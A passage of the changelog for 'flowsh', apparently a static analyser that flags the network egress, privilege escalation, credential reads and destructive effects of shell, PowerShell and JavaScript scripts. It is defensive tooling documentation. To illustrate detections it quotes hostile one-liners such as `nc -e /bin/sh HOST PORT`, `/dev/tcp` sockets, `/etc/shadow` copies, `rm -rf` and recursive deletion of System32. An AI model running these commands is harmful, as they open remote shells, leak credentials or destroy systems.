  `NetEgress(⊤)` beside the unknown-receiver ⊤ like the synchronous
  spellings — the async forms are exactly what an obfuscating author picks.

### Fixed

- **The `isainfo` knowledge-base row states only the real spellings.** The
  row fabricated a `-p` flag, a value-taking `-u` option and an `ISA`
  positional that the Solaris command does not have, so `isainfo -u
  /etc/passwd` reported a precise, non-conservative `Stdio{/etc/passwd}` the
  real command cannot print, and it also declared `-e`/`-N`/`-B` spellings
  outside the Oracle man page's synopsis (`isainfo [ [-v] [-b | -n | -k] |
  [-x]]` — only `-b`, `-k`, `-n`, `-v`, `-x`), so `isainfo -B -N` reported a
  precise covered `Stdio` fact for a flag combination that usage-errors and
  prints nothing. The row now declares exactly the synopsis's flags — all
  pure stdout queries — and any other spelling binds no fabricated fact
  (the unknown-flag note names it loudly instead). The KB is a critical
  trusted asset; wrong semantics silently blind every consumer.
- **PowerShell name resolution is exact-name everywhere.** Script-declared
  names win in their own namespaces before the built-in tables: a spelling
  resolves through the script's aliases, the built-in aliases and the
  cmdlet table in precedence order, and only a spelling that resolves to
  nothing is an external application. The script's function table is
  consulted under the invoked spelling and under the alias- or
  cmdlet-expanded canonical — PowerShell resolves one name through
  alias → function → cmdlet and an alias expansion re-enters that order, so
  `function get-content` runs for `gc` too and its opaque body keeps the
  report conservative — and a script-declared name carrying an `.exe`
  suffix (`Set-Alias curl.exe Invoke-Expression`, `function curl.exe`) is
  an exact-name entry real PowerShell honors: it resolves, while the bare
  stem's script alias or function does not run for the suffix spelling.
- **The `.exe` stem strip is gone; a suffix spelling is an unknown
  external.** Real PowerShell resolves aliases, functions and cmdlets by
  exact name only, so an application-named suffix spelling is never a
  namespace entry — `curl.exe` is not the `curl` alias
  (`Invoke-WebRequest`), and a cmdlet-named one (`get-content.exe`) is not
  the cmdlet: on Windows the former runs the real application
  (`C:\Windows\System32\curl.exe`), whose flag semantics the tables do not
  model, and the latter fails with CommandNotFoundException and runs
  nothing. The strip therefore bound programs that never run and presented
  their facts as precise (`conservative=false`, certainty `Certain`): a
  fabricated filesystem write of a URL, mis-attributed why-trace atoms, a
  credential read dropped for a command that does start, and cmdlet facts
  bound for one that does not. Any unresolved suffix spelling now takes the
  unknown-external path — the honest `CodeExec(⊤)` with `conservative=true`
  the spelling had before the strip existed. The exact-name precedence of
  the previous entry stands.
- **The stdin-delivered-program walk fires only when stdin is the program.**
  The heredoc/pipe walk is now gated on the invocation actually reading its
  program from stdin (`stdinIsProgram`): `printf x | bash -c cat`, a script
  operand, or awk's program operand feed stdin to that program as DATA, and
  walking the bytes as code fabricated the phantom program's effects (a
  concrete `rm -rf` on a report whose facts must be real). The walk also
  stays a shell-sink precision addition: a non-shell interpreter (`python3
  -`) reads its program from stdin too, but that program is not shell
  source — parsing it as bash fabricated effects the real invocation cannot
  have (`python3 - <<EOF … EOF` dies on the first shell line instead of
  writing anything) — so those spellings rest on the sink's ⊤ like any
  other unmodelled program. Bare and `-` shell spellings still walk; the
  predicate errs toward skipping — the sink's ⊤ covers the stdin bytes
  either way. A body the grammar rejects no longer degrades silently: real
  bash reads an unterminated here-document (the nested spelling where the
  inner heredoc consumes the outer body's delimiter) to the end of the
  input and executes it, so the walk synthesizes the missing delimiter
  once — exactly where bash stops reading — and the inner concrete facts
  still surface; a body no synthesis can repair carries the loud
  degradation note beside the sink's ⊤. A parse-only invocation (`bash
  -n`, bash `-D`) never executes the stdin it reads, so the walk skips
  those spellings too instead of fabricating the phantom program's
  spawn. An xargs-delivered payload is operand words, not the program:
  real xargs places the input items on the payload argv (a command
  `printf 'rm -rf /tmp/xy' | xargs sh` executes nothing — real sh
  opens a script literally named by the first item), so the walk skips
  payloads reached through an xargs wrapper instead of fabricating
  their destructive facts, and the csh/tcsh/fish shells leave the walk
  like the non-shell interpreters — their stdin program is not sh
  source. The print-and-exit spellings (`--help`, the long `--version`)
  never read stdin and skip the walk too — while the short `-v` is
  verbose and keeps walking — and the blank-separated opener (`<< EOF`)
  is recognized by the unterminated-body synthesis like the attached
  form.
- **The stdin-delivered-program walk is bounded.** `execKnownStdinBody` shares
  `payloadDepth` with the command-operand walk and stops at the same
  `maxPayloadDepth` bound: a heredoc chain nested past the bound degrades to
  the sink's ⊤ plus a note instead of re-parsing the remaining body at every
  level — that per-level re-parse sat outside the step budget and was
  quadratic in the source size (~2 s for a 74 KB depth-4000 chain, unbounded
  at the stdin sizes the CLI accepts). Within the bound nothing changes: the
  innermost body's effects still surface.
- **The opaque-function body scan is memoized, complete, and
  deterministic.** The download-primitive closure ran per call statement — a
  script that calls a function a thousand times re-scanned the whole
  function table a thousand times (33 s of lowering measured on a 37 KB
  bound-legal source) — and walked the function table in Go map order, so
  the same report could carry two contradictory orderings of the same
  primitive list. The closure is now defined extensionally — the union of
  body primitives over the reachable set, computed by one reachability walk
  and memoized per function — so a call cycle contributes both bodies to
  both closures (the recursion-based shape cached a pruned partial for a
  function whose closure runs back through its caller), the per-body work is
  a single scan with the rare dotted spellings anchored separately, and the
  result order is fixed, making the notes stable across runs and statement
  orders; the per-function reachability walks are bounded by the frontend's
  64 KiB source cap (a maximal adversarial call chain measured ~0.2 s of
  lowering).
- **The `.Where{` normalizer is anchored on the dot and linear.** The member
  pattern is now recognized only at a code-state `.` — an identifier merely
  ending in `where` (`x9where{ … }`) was rewritten into call form whenever a
  real `.Where{` appeared elsewhere in the same source — and the
  case-insensitive name compare runs in place instead of lowering the rest of
  the source for every candidate dot: a scan that measured 644 ms on a
  maximal 64 KiB source, before the parse clock is armed. A cumulative
  scan-work cap also retires the residual super-linear shape (blocks that
  oscillate around the nesting bound make every match's brace scan run to the
  end of the source): past the cap the pass abandons the rewrite entirely and
  the source degrades loudly.
- **The PowerShell download-primitive scan sees the body, not the
  header.** The text recorded for an opaque function was the whole
  `function_statement` span, header included — so a function whose name
  equals a download primitive matched the scan without any download in
  its body: `function Invoke-RestMethod { Get-Content /tmp/log.txt }`
  reported a transitive `NetEgress(⊤)` beside a note claiming the body
  contains download primitives that are not there. The recorded text is
  now the function's program block — the name cannot match, the
  `referencedFuncs` closure edges stay exact (a body-only reference to
  another function is what they cite), and a comment inside the body
  remains a documented safe-direction match.
- **A descriptor a walked payload body binds dies with the body.** The
  heredoc and command-operand walks restored the cloned abstract state but
  not the process-lifetime descriptor tables, so a bare `exec 3<
  /tmp/tls.key` inside a walked body leaked its binding into the enclosing
  script: the enclosing `/dev/fd/3` spelling resolved to the file the body
  opened — a concrete read target the real invocation cannot produce (the
  body's interpreter process is gone), and, paired with an upload spelling,
  a fabricated Critical credential-exfiltration finding. The walks now
  snapshot the descriptor and process tables (`fdFile`, `fdDest`,
  `socketFD`, `coprocs`) and run their bodies on copies: the body inherits
  the enclosing bindings, its own die with it, and a binding made and used
  inside the same body still resolves.
- **An incomplete PowerShell script never lowers to a clean report.** The
  parse-recovery relaxation skipped every zero-width recovery marker,
  including MISSING tokens: an unclosed function brace made tree-sitter
  recover with a missing `}`, the function body swallowed every following
  statement, and — the body being opaque and never called — the incomplete
  script lowered to an empty, non-conservative report (the
  `Remove-Item C:/Windows/System32 -Recurse` inside it vanished entirely),
  where the pre-recovery analysis degraded the shape to the whole-program
  ⊤. A MISSING token now escalates to that same whole-program ⊤ (only
  genuinely empty ERROR markers stay skipped), lowering forces
  `conservative` with a naming note whenever the tree recovered from
  ERROR/MISSING nodes at all, and the degradation corpus pins the shape.
- **CRLF scripts recover the shorthand.** The here-string opener is
  recognized across the CRLF terminator, so a Windows line-ending script —
  the platform whose installers the pass exists for — no longer mis-lexes
  `@'` as a plain quote (which hid later shorthands behind a mis-closed
  string and degraded them to a loud ⊤).
- **A wrapper named through a variable reads its options.** The dynamic
  wrapper elevation (`X=sudo; $X …`) built its synthetic invocation from the
  bare wrapper name alone, so every dynamic spelling read as a bare
  privileged call: the semantically identical `X=sudo; $X -l` claimed the
  PrivEsc the literal `sudo -l` (an inert list form) correctly denies, and a
  command-less `X=sudo; $X` claimed an elevation for a line that runs
  nothing. The invocation is now reconstructed with the resolved name as a
  literal head word and peeled by the same unwrapping, so the wrapper's own
  options decide exactly as the literal spelling's — `-l`/`-k`/`-v` stay
  inert with their runs-nothing notes, `-u nobody` de-elevates with its
  note, a line that names no command elevates nothing, and the genuine
  elevations (`$X rm …`, `-u root`) still fire — under a path-qualified
  resolved name too (`X=/usr/bin/sudo; $X …`, the spelling installers
  actually use). One shape stays coarse by construction: options packed
  inside the variable's value (`X='sudo -u nobody'; $X …`) are argv words
  of the expansion, not invocation words, so the consult may over-report
  the elevation — the safe direction, with the statement's ⊤ standing
  either way.

## [v0.9.0] - 2026-11-30

### Added

- **PowerShell network visibility (P2).** A member download/upload call
  (`DownloadFile`, `DownloadString`, `DownloadData`, `UploadFile`,
  `UploadString`, …) on a receiver of unknown type states its transfer as
  `NetEgress(⊤)` beside the ⊤; an external executable's `.exe` suffix
  (`curl.exe`, deno's installer spelling) resolves through the stem to the
  curl model; and a call that lands on a function defined in the script scans
  that body — transitively over the functions it names — for download
  primitives, surfacing each as a transitive `NetEgress(⊤)` while the body
  stays opaque. The official 6-script posh installer corpus is
  pinned (`testdata/official/posh/`) with the under-reporting gate
  (`tests/ps/official_corpus_test.go`): every script with a real download
  reports NetEgress — 3/6 fail-open baseline is driven to zero.
- **The official bash installer corpus.** The seven installers
  are pinned (`testdata/official/bash/`) with a coverage gate
  (`tests/bash/official_corpus_test.go`): every script is covered, concrete
  facts survive beside the degradation causes, and nvm's real
  PrivEsc is pinned.
- **The adversarial obfuscation corpus.** Ten hand-authored obfuscation-class
  scripts (`testdata/adversarial/`) pin the outcome distribution at exactly
  **6 caught / 4 degraded / 0 blind**
  (`tests/analysis/adversarial_corpus_test.go`): in-flight decode exfil,
  heredoc payloads, static base64 decode→execute, hex and octal decodes,
  dynamic sudo, braced wrappers, fragment-joined commands, eval indirection
  and the `-EncodedCommand` launcher.
- **Knowledge-base additions.** `ldd` (glibc dependency inspector: FSRead of
  the operands, ProcSpawn for the loader run, inert version flags) and
  `isainfo` (Solaris ISA query: pure Stdio) resolve the platform-check shapes
  the official installers use, which the analysis previously left
  unresolved.
- **The degradation corpus group.** The alias-with-pipeline case — bash,
  POSIX and PowerShell spellings — and a dynamically-named command feeding an
  interpreter are pinned (`testdata/corpus/degradation_*.json`) behind
  `TestDegradationNoSilentDrops`: an unresolvable construct must surface as
  Conservative / ⊤ / a note, never vanish. This is the P1 acceptance
  criterion.

### Fixed

- **The `.Where{scriptblock}` operator shorthand parses (P1).** PowerShell's
  ForEach/Where operators accept a script-block argument with braces and no
  parentheses; the grammar only models the call form, so pyenv-win's
  installer collapsed to one ⊤. The frontend now rewrites the shorthand into
  the call form in one lexer-aware pass (`front/ps/normalize.go`) and maps
  every parsed position back onto the original bytes, so reported locations
  address the script the user wrote. The `.ForEach` spelling is deliberately
  not rewritten (the `foreach` keyword lexes as the statement keyword even in
  member position) and degrades to ⊤ loudly. All six official posh corpus
  scripts now parse fully — zero parse failures.
- **Parse recovery works for real script files.** The whitespace-only ERROR
  nodes the grammar leaves as recovery markers no longer escalate the last
  statement's recovery to ⊤ (every real file ends in a newline, which made
  the recovery paths dead for files while alive for the newline-less test
  literals), and the forward-slash operand tail (`chmod 755
  $Destination/pwsh`, Microsoft's install-powershell.ps1 class) lowers
  best-effort: the surviving statement is reported and the un-bindable tail
  degrades to an explicit ⊤. The backslash operand tail stays a hard ⊤ —
  that doctrine is unchanged.
- **Heredoc bodies contribute effects (P2).** Statically-known stdin
  delivered to an interpreter — a heredoc body or an echo/printf pipe — is
  walked in a cloned state, so the body's own effects surface beside the
  sink's ⊤; unknown stdin never walks and stays the download cradle.
- **A dynamically-named wrapper elevates (P2).** `SUDO=sudo; $SUDO rm -rf …`
  and the braced `${SUDO} …` spelling claim PrivEsc exactly as the literal
  `sudo` does, via a synthetic wrapper invocation through the resolver seam.

## [v0.8.1] - 2026-11-28

A security-review hardening release. A second review closes its silent-miss
findings — the cases where a real effect could go unreported — across the
binder, the egress grammar, the bash and PowerShell frontends, the `--lang
auto` join, batch mode and the knowledge base; the policy package turns
fail-closed over effect kinds; CI pins every third-party action to a full
commit SHA; and the regression suites move into an external `tests/` tree.
The frozen contract tags stay at `effect-ir/v2` and `flowsh/v3`.

### Added

- **The report join `api.LubReports`.** Returns the least upper bound of two
  reports of the same input analysed under different dialects: the first
  report's presentation with the union of both effect sets, either report's
  ⊤/conservative flags, and a score recomputed over the union so it is never
  lower than either (`api/api.go`, `internal/analysis/auto_lub.go`). It is
  the join a dialect-sniffing caller applies when both dialects cover the
  input, so the sniffed presentation can never weaken the verdict.
- **Knowledge-base `valueFrom: matched`.** A `positional` parameter may now
  target the word it was matched by — the subcommand alias itself, so
  `npm test` reports `CodeExec|Direct|[{test}]` for the alias rather than
  treating `test` as an operand after it. The loader accepts the new value
  source only on `positional` parameters and rejects it on flags and `self`
  parameters (`kb/schema.go`); the schema stays at `effect-kb/v4`, and
  `specs/domains/knowledge-base.md` and `docs/kb-howto.md` record the
  contract.

### Changed

- **The policy package is fail-closed over effect kinds.** `policy.Config`
  gains a `Default` action applied to every reported effect kind without an
  `Effects` entry, and its zero value is Deny, so `Config{}` never allows a
  covered report: an effect kind is permitted only by an explicit `Effects`
  Allow or an explicitly configured `Default` (`policy/policy.go`). A
  configuration that relied on the empty `Effects` map matching nothing must
  now list the kinds it permits as `Allow`, or set `Default: Review` or
  `Default: Allow` for a less restrictive baseline; an explicit
  `Default: Allow` still leaves unknown and conservative analysis at Review
  or Deny. An `effect:<Kind>` match now also names a `Default` denial for a
  kind without an entry (`specs/domains/policy.md`, `docs/embedding.md`).
- **CI pins every third-party action to a full commit SHA.** Every `uses:`
  reference in the CI and release workflows names a 40-hex commit SHA with
  the version in a trailing comment (`actions/checkout` v4.4.0,
  `actions/setup-go` v5.6.0), a workflow-side guard step rejects any
  reference that is not a full SHA, and a Go test in `tests/cli` enforces
  the same invariant, so a moved upstream tag cannot run under a job holding
  `contents: write`, `id-token: write` or `attestations: write`
  (`.github/workflows/ci.yml`, `.github/workflows/release.yml`,
  `tests/cli/ci_invariants_test.go`).
- **Go 1.27.4.** The `go.mod` directive moves from `1.27` to the 1.27.4
  security patch, which CI installs exactly through `go-version-file`; the
  `CONTRIBUTING.md` version quote moves with it.
- **The regression suites move into `tests/`.** The per-package regression
  and pin suites leave the source packages for external test packages under
  `tests/` (`analysis`, `bind`, `cli`, `engine`, `kb`, `policy`, `bash`,
  `ps`), leaving only same-package unit tests that need unexported access.
  The review-oriented names stand on their own behaviour pins:
  `bind/review_fixes.go` becomes `bind/binding_corrections.go`,
  `front/bash/review_b.go` becomes `front/bash/interp_extensions.go`, the
  `security_review_*` corpus files become `hardening_*`, and the
  finding-number annotations come out of comments and test names. The
  unused race-detector constants are gone and the race-budget rationale
  lives in `parseBudgetMicros` (`front/ps/budget_race.go`).

### Fixed

- **Silent-miss findings closed across the analysis stack.** Each of these
  could report nothing — or less than the program implies — where a real
  effect was present:
  - **Binder and egress grammar.** socat's address options and unmodelled
    address types no longer drop the egress the address implies; obfuscated
    IPv4 spellings (`0x7f000001`, `2130706433`) and the Win32
    extended-length UNC introducers (`\\?\UNC\host\share`,
    `//?/UNC/host/share`) resolve to their host shapes; `scp`'s multi-source
    uploads pair every source with the destination; and `ssh -o` directives
    model what they carry — `IdentityFile`, `CertificateFile` and
    `IdentityAgent` report the credential access `-i` does,
    `SendEnv`/`SetEnv` forward the named environment to the server, and
    `RemoteCommand` is the exec channel (`bind/binding_corrections.go`,
    `bind/runner.go`, `engine/hostshape.go`).
  - **Unbounded targets escalate.** An effect whose target is unbounded now
    carries the canonical `CodeExec`-over-⊤ beside the named effect, so a
    report never states a specific effect and a ⊤ without its corresponding
    sink (`internal/analysis/analyze.go`).
  - **Bash frontend.** The interpreter tracks the working directory — `cd`,
    `pushd`, `popd` with `CDPATH` candidates, and `env -C` — and resolves or
    degrades later relative paths against it; a bare `exec` redirection
    (`exec 3<file`, `exec 3<>/dev/tcp/host/port`) persists for the commands
    that follow, and a socket fd is remembered so the upload through it
    pairs; `coproc` records the egress its command implies; `unset -f`
    removes a declared function from the executable table, so
    `curl() { :; }; unset -f curl; curl …` no longer calls the dead body;
    `unalias` and `shopt -u expand_aliases` stop an alias from rewriting
    later command words; and `shopt nocasematch` and `lastpipe` decide which
    case arm runs and whether the last pipeline stage's assignments survive
    (`front/bash/exec.go`, `front/bash/builtins.go`,
    `front/bash/interp_extensions.go`).
  - **PowerShell frontend.** The parser and the cmdlet models gain parameter
    abbreviations, environment reads, remote writes, persistence payloads
    and `RunLevel` escalation (`front/ps/parse.go`, `front/ps/lower.go`,
    `front/ps/aliases.go`, `front/ps/wordeval.go`).
  - **`--lang auto` joins both dialect reports.** The text is always
    analysed under the sniffed dialect *and* the alternate shell dialect;
    when both reports are covered the verdict is their least upper bound
    through `api.LubReports`, so a covered-but-weaker sniffed report can no
    longer hide a stronger one, and when neither covers, the
    ⊤/conservative degradation carries the canonical `CodeExec`-over-⊤
    effect beside the flags (`cmd/flowsh/main.go`, `specs/domains/cli.md`).
  - **Batch mode tracks state across lines.** A line that changes the
    working directory (`cd`, `pushd`, `popd`, `CDPATH`) degrades the
    relative paths of later lines instead of resolving them against the
    original directory; a line whose report marks a write as secret-bearing
    (`cp /etc/shadow /tmp/s`, `ln -s /etc/shadow /tmp/s`) stages the path,
    so a later line's read of it pairs with the staged secret; and the
    assignment recogniser now also matches the parameter-expansion forms
    (`${T:=word}`, `${T=word}`) (`cmd/flowsh/main.go`).
  - **Knowledge base.** Effect-row updates across sixteen documents — the
    package managers, toolchains, network, build and security tools among
    them — add the subcommand, flag and value shapes the findings turned on.
- **Corpus coverage for the findings.** Seven new hardening corpus documents
  (bash taint/secret/stdin, binder/egress grammar, knowledge-base rows,
  PowerShell, with POSIX and JavaScript copies of the bash-b bundle) and
  widened name-resolution pins grow the corpus from 460 to 674 cases; the
  latency baseline is re-pinned at 674 with `recallMisses` still 0 and all
  latency thresholds unchanged.

## [v0.8.0] - 2026-11-08

A JavaScript-precision release. The bounded JavaScript frontend stops treating
every modelled Node `fs` and `path` call as opaque code execution and reports
its real effect through a new JavaScript knowledge base, and a separate bash
fix stops a host-assumed variable from pruning a `case` arm. The frozen
contract tags stay at `effect-ir/v2` and `flowsh/v3`.

### Added

- **JavaScript filesystem and path effect models.** Modelled Node `fs` and
  `path` APIs now report precise effects through a JavaScript knowledge base
  instead of degrading to ⊤: `require('fs').writeFileSync('/tmp/out', …)`
  reports `FSWrite|Direct|[/tmp/out]`, where v0.7.0 reported `CodeExec|Direct|*`
  ([ADR-0020](specs/decisions/0020-javascript-filesystem-models.md)). The
  binding lives in `bind/js.go`, `bind/js_options.go` and `bind/js_path.go`,
  the module-resolution seam in `front/js/modules.go`, and the report assembly
  in `internal/analysis/javascript.go`; `api.JavaScriptContext` supplies the
  offline POSIX home/cwd paths the models resolve against. A new
  `specs/domains/javascript-filesystem.md` records the contract, and the latency
  baseline is re-pinned at 460 cases.
- **The JavaScript knowledge base.** Two new documents carry the models —
  `kb/data/js-filesystem.yaml` (Node `fs`, `fs/promises` and the frozen
  `fs.constants` namespace) and `kb/data/js-path.yaml` (`path` and `os`) — and
  `kb/js.go` / `kb/js_decode.go` add the offline builtin namespace types
  (`JSModule`, `JSCall`) they decode into, beside the YAML command namespace the
  other dialects already use. An `internal` namespace is reachable only through
  another module's property and never through `require`, so the models mirror
  Node's own resolution rules: `fs.constants` is a property namespace, not a
  requireable module, and its platform-dependent members (`O_CREAT` and friends)
  deliberately stay unknown.
- **Knowledge-base schema `effect-kb/v4`.** The schema moves to `effect-kb/v4`
  and all 25 embedded documents now declare it. The loader still accepts
  `effect-kb/v2` and `effect-kb/v3` (`kb/schema.go`), so an out-of-tree document
  written against an older schema is not broken by the move.
- **Corpus coverage for the models.** A new corpus document
  (`testdata/corpus/filesystem_js.json`, 51 cases) pins the filesystem and path
  models, and the JavaScript GuardFall bundle grows by 12 core-module cases:
  `import` and the `export`/re-export forms under `if`, `else` and `do`, plus
  `os.homedir()` compared in an `if` and in a `switch`. Each must stay covered
  rather than resolve to the single branch the host appears to take.

### Changed

- **Comparable form.** `CommandCall.identity()` length-prefixes every field, so
  the boundaries of the call key are injective, and a redirection's `Known`
  flag now takes part in it (`internal/analysis/canonical.go`).
- **CI.** The macOS runner is pinned to `macos-15` rather than the floating
  `macos-latest` label, which migrated to macOS 26 and would silently re-time
  the latency gates; the `macos-14` images were retired, so `macos-15` is the
  floor (`.github/workflows/ci.yml`).
- **Documentation.** The specification set is refreshed across the index, the
  architecture and contract documents and the domain specs, which gain a
  dedicated `specs/domains/bash-frontend/wrappers.md`; the user-facing guides
  (`README.md`, `docs/cli.md`, `docs/report-json.md`, `docs/kb-howto.md`,
  `docs/embedding.md`, `docs/development/roadmap.md`), `CONTRIBUTING.md` and
  `AGENTS.md` are brought in line with the released behaviour.
- **Security policy.** `SECURITY.md` is rewritten around the boundaries the
  current tree actually has rather than the ones it used to have: it names the
  JavaScript knowledge base and its models, records the caller-supplied
  `api.JavaScriptContext` as a trusted input surface, documents the complete CLI
  flag and exit-code contract (including why `--file` is deliberately absent),
  and describes `policy.New`'s fail-closed construction. Four accepted precision
  trade-offs are added to Known Risks, the "no runtime I/O on the analysis path"
  invariant is stated as a checkable import boundary, and the four fuzz targets
  (`bind.FuzzBind`, `bash.FuzzParse`, `ps.FuzzParse`, `js.FuzzAnalyze`) are named
  as part of the gate.

### Fixed

- **A host-assumed variable no longer prunes a `case` arm.** A `case` subject
  whose value is a host-assumed default (`$HOME`, `$USER`) is no longer treated
  as known, so every arm is executed instead of only the one the assumed value
  appears to match — and a pattern that is itself host-assumed makes the match
  unknown. The assumed marker follows the value through a copy (`H=$HOME`), a
  `for` loop's items, a declaration and a `+=` append, so
  `case $HOME in /root) ;; *) … ;; esac` reports the fall-through arm's effects
  rather than nothing (three GuardFall `E` witnesses pin it).

## [v0.7.0] - 2026-10-24

A dialect-and-hardening release. A third frontend joins the analyser — a
bounded JavaScript value and control-flow evaluator — and a wide security
review closes findings across the binder, the engine and both existing
frontends. The frozen contract tags stay at `effect-ir/v2` and `flowsh/v3`.

### Added

- **JavaScript dialect (`front/js`).** `flowsh --lang js` analyses a JavaScript
  program through a new bounded frontend: tree-sitter parsing with
  position-preserving normalization (`front/js/parse.go`), typed values and
  immutable container snapshots over a case-sensitive lexical state
  (`front/js/value.go`), expressions, literals and destructuring inputs
  (`front/js/expr.go`), and statements, scope, hoisting, completion states,
  loops, `switch` and exceptions (`front/js/exec.go`). It evaluates a bounded
  statement/expression subset and produces values and control flow; function
  invocation, module resolution and Node API effect knowledge remain later
  milestones, and unsupported execution degrades to the shared ⊤
  ([ADR-0018](specs/decisions/0018-javascript-semantic-kernel.md),
  `specs/domains/javascript-frontend.md`). The dialect's canonical spelling is
  `js`, with the aliases `javascript`, `node` and `nodejs`
  (`api.LangJavaScript`, `api.ParseLang`, trimmed and case-insensitive);
  `--lang auto` still selects bash or PowerShell only. Evaluation stays bounded
  on every host: source size and raw delimiter depth are checked before
  parsing, a two-second parser deadline is kept in every build including
  `-race`, and normalization and evaluation carry depth, node, step, value-size
  and recording limits. The conformance corpus gains a JavaScript bundle
  (`testdata/corpus/guardfall_js.json`, GuardFall A–E conservative coverage)
  and the latency baseline is re-pinned at 394 cases. `policy.Evaluate` accepts
  a `js` report language instead of denying it as `invalid_report`, and
  SECURITY.md names the new frontend's degradation and bounds.
- **Supply-chain gates.** CI verifies the module graph against `go.sum`
  (`go mod verify`) and runs `govulncheck@v1.9.0`, which exits non-zero on a
  vulnerability reachable from this module and so blocks the merge. The scan
  deliberately runs on every runner rather than on Linux only, because the
  scanner resolves the call graph for the host `GOOS`/`GOARCH` and the release
  matrix ships more than one platform; the release workflow runs the same
  pinned scan before GoReleaser, so a reachable vulnerability blocks a release
  and not only a merge (`.github/workflows/ci.yml`,
  `.github/workflows/release.yml`).

### Changed

- **The CLI reads no caller-named file: `--file` is removed.** The input
  surface is the positional argument and stdin only, so the CLI cannot be
  turned into an arbitrary-file-read primitive; `--batch` reads its lines from
  stdin. The exit-code descriptions narrow with it — exit 2 is now "unknown
  flag or unknown `--lang`", exit 3 "stdin could not be read, or the command
  was empty" — while the exit-code numbers themselves and the report contract
  are unchanged.
- **`--lang auto` falls back across dialects.** The sniffed dialect is analysed
  first and, when its report is not `Covered()`, the other one is analysed too;
  when neither dialect can bound the input the report is forced to ⊤ and
  conservative with the reason "no dialect could bound the input", instead of
  returning the first dialect's uncovered report (`cmd/flowsh/main.go`).
- **Knowledge-base schema `effect-kb/v3`.** Per-parameter `also` effects and
  value-gated destructive rows let one parameter contribute a second effect and
  a destructive row fire only on a matching value; the loader still accepts
  `effect-kb/v2` (`kb/schema.go`).

### Fixed

- **Hardening findings closed across the binder, the engine and both
  frontends.** The binder gains mode-dependent operation handling for
  single-file compressors and for tar's old-style option bundle, and
  chmod/install SUID escalation detection, plus corrections for the `sed`
  script sub-language, `ssh -o` exec directives, attached short options,
  long-option prefixes, curl's file grammars, option/script/response files,
  upload source reads, whole-environment dumps, subcommand remote egress and
  exec-bearing `git config` keys. The engine gains UNC/host-path remote-write
  sinks, secret staging across commands, environment credential sources,
  block-device breadth, normalized secret-path matching and linear
  canonicalisation. The bash frontend is hardened (wrapper peeling, alias
  expansion, the hash table, `PATH` rebinding, xargs placeholders, credential
  reads, stdin command languages, the brace estimator) and so is the PowerShell
  frontend (alias state, drive mappings, session channels, launchers, parse
  bounds, host-agnostic registry persistence). Regression tests pin each
  finding.
- **Refined effect targets for a SUID install and for `nc -e`.**
  `install -m 4755 "$STAGE" /usr/bin/svc` now reports the mode on `FSMeta`
  (`FSMeta|Direct|[4755]`) and the installed path on `PrivEsc`
  (`PrivEsc|Conditional|[/usr/bin/svc]`) — v0.6.0 reported the two the other
  way round — and gains the `FSWrite|Direct|[/usr/bin/svc]` the install
  performs; and `nc -e /bin/sh HOST PORT` reports `CodeExec|Direct|[/bin/sh]`
  rather than a bare `ProcSpawn|Direct|[/bin/sh]`.
- **A direct `Bind` call reports the `env` exec channel.** The binder's copy of
  the shell's environment-assignment channels lowers exec-bearing assignments
  (`LD_PRELOAD`, `JAVA_TOOL_OPTIONS`, `TAR_OPTIONS`, `GIT_CONFIG_*`) to
  `CodeExec` through the exported `bash.ExecEnvVar`/`bash.ExecEnvEffect`, so a
  `Call` handed directly to `Bind`/`BindBash` reports the same sink the
  interpreter emits. A normalized assignment with no value is treated as
  known-empty, so clearing the variable runs nothing.
- **One wording for both parse-budget clocks (PowerShell).** An exhausted
  budget that the parser's own clock observed (`SetTimeoutMicros` →
  `ParseStoppedEarly` with `ParseStopTimeout`) now carries the same canonical
  "µs budget" reason as the wall-clock wrapper `parseWithBudget`, instead of
  "parse stopped early (timeout)"; other stop reasons keep the generic wording.
  Which clock observes the budget first is a scheduling race, so the split
  wording let the timeout wording pin and the determinism gate's classifier
  disagree about the same run on a loaded host.
- **The determinism gate tolerates a host-load parse-budget trip.** The
  concurrent gate asserted byte-identity for every result, but a PowerShell
  parse runs under a wall-clock budget, so a loaded host can turn a benign
  source into a ⊤ result. Such a mismatch is now classified as a host-load trip
  and tolerated only when a sequential re-analysis reproduces the reference; a
  concrete difference, a failure, or a ⊤ for any other reason still fails
  ([ADR-0019](specs/decisions/0019-determinism-gate-parse-budget-trip.md)).

## [v0.6.0] - 2026-10-15

A policy-and-privilege release. A new optional public policy package turns a
report into an allow/review/deny decision, and the bash binder learns to
elevate a command through the `sudo` wrapper.

### Added

- **Report policy package.** The optional public package
  `github.com/v0lka/flowsh/policy` evaluates an `api.Report` under trusted,
  caller-owned Go configuration and returns an `Allow`, `Review` or `Deny`
  decision with deterministic, sorted reason codes
  ([ADR-0017](specs/decisions/0017-report-policy-package.md)). `New` validates
  the configuration and copies its maps, defaulting `Unknown` to `Deny`,
  `Conservative` to `Review`, `Exfiltration` to `Deny`, `Cradle` to `Review`
  and `Ingest` to `Allow`, with empty `Effects`/`Grades` maps; `Evaluate`
  validates the report's tool name/version, schema version, canonical language
  and grade before applying rules, so a missing, invalid or incompatible report
  denies with `invalid_report`, an otherwise-valid report whose `Covered()` is
  false denies with `uncovered_report`, and a nil or zero policy denies with
  `invalid_policy`. All matching restrictions combine with
  `Deny > Review > Allow`; unknown (`Top || HasTop()`) and conservative
  analysis always require Review or Deny, and an Allow rule never overrides
  another restriction. Decisions carry only the stable signal names
  (`unknown`, `conservative`, `exfiltration`, `cradle`, `ingest`),
  `effect:<kind>` and `grade:<grade>`, never analysed text. The package depends
  only on `api` and `engine`, performs no I/O or command execution, and leaves
  analysis, scoring, the CLI report and the report contract unchanged; it amends
  ADR-0010's framing of `api` as the sole public surface while `api` remains the
  analysis entry point. A new `specs/domains/policy.md` records the contract,
  and `docs/embedding.md`, `README.md`, `SECURITY.md`,
  `specs/architecture/layers.md` and `specs/INDEX.md` name the decision layer.
- **sudo wrapper elevation (refined -u).** The bash frontend now carries each
  peeled wrapper's option words and source position into `bind.Call`
  (`Wrapper{Name, Options, Pos}` — a source-breaking type change for code that
  imported `bind` directly and read `Wrappers` as `[]string`; the serialized
  report contract is unchanged), and the binder runs a wrapper-elevation pass
  before resolving the inner command: a wrapper whose knowledge-base record
  declares a PrivEsc parameter (`sudo`, new in `kb/data/security.yaml`) binds
  its own command line via `parseArgs` and elevates by the refined -u doctrine —
  no `-u`/`--user`, or a literal value naming root (`root`, or the numeric
  spellings `0`, `00`, `#0`), yields a certain (`Direct`) `PrivEsc` targeting
  `root`; a literal non-root target (`sudo -u nobody …`, `sudo -u '#1000' …`)
  yields no elevation plus an explanatory note; a missing, dynamic, repeated
  (`sudo -u a -u b`) or option-shaped value keeps the certain elevation over an
